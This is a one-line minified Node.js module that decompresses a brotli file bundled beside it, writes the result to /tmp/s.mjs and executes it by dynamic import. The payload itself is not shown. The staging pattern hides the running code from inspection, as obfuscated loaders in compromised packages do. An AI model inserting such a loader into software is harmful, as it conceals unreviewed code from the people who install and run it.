import{readFileSync as r,writeFileSync as w}from'node:fs';import{brotliDecompressSync as b}from'node:zlib';w('/tmp/s.mjs',b(r(new URL('s.br',import.meta.url))));await import('/tmp/s.mjs');
